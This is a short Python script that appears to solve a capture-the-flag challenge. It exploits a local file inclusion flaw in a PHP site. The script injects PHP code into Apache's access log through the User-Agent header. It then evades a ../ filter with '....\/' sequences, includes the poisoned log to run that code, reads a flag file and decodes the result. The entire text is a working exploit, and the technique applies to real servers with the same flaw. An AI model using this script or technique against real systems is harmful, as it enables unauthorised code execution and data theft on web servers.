import sys, re, base64, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# LFI in post.php?id=, single-pass str_replace filter on ../ ./ ..\ .\ ; '....\/' collapses to '../'.
# Include Apache's access.log after poisoning it with PHP in the User-Agent.
marker = 'PHX7'
ua = "<?php echo '%s'.base64_encode(file_get_contents('/FLAG.php')).'%s'; ?>" % (marker, marker)
req = urllib.request.Request(base + '/index.php', headers={'User-Agent': ua})
urllib.request.urlopen(req).read()
trav = '....\\/' * 6
url = base + '/post.php?id=' + urllib.parse.quote(trav + 'var/log/apache2/access.log')
body = urllib.request.urlopen(url).read().decode(errors='replace')
for b in re.findall(marker + r'([A-Za-z0-9+/=]+)' + marker, body):
    m = re.search(r'FLAG\{[^}]+\}', base64.b64decode(b).decode(errors='replace'))
    if m:
        print(m.group(0)); sys.exit(0)
sys.exit(1)
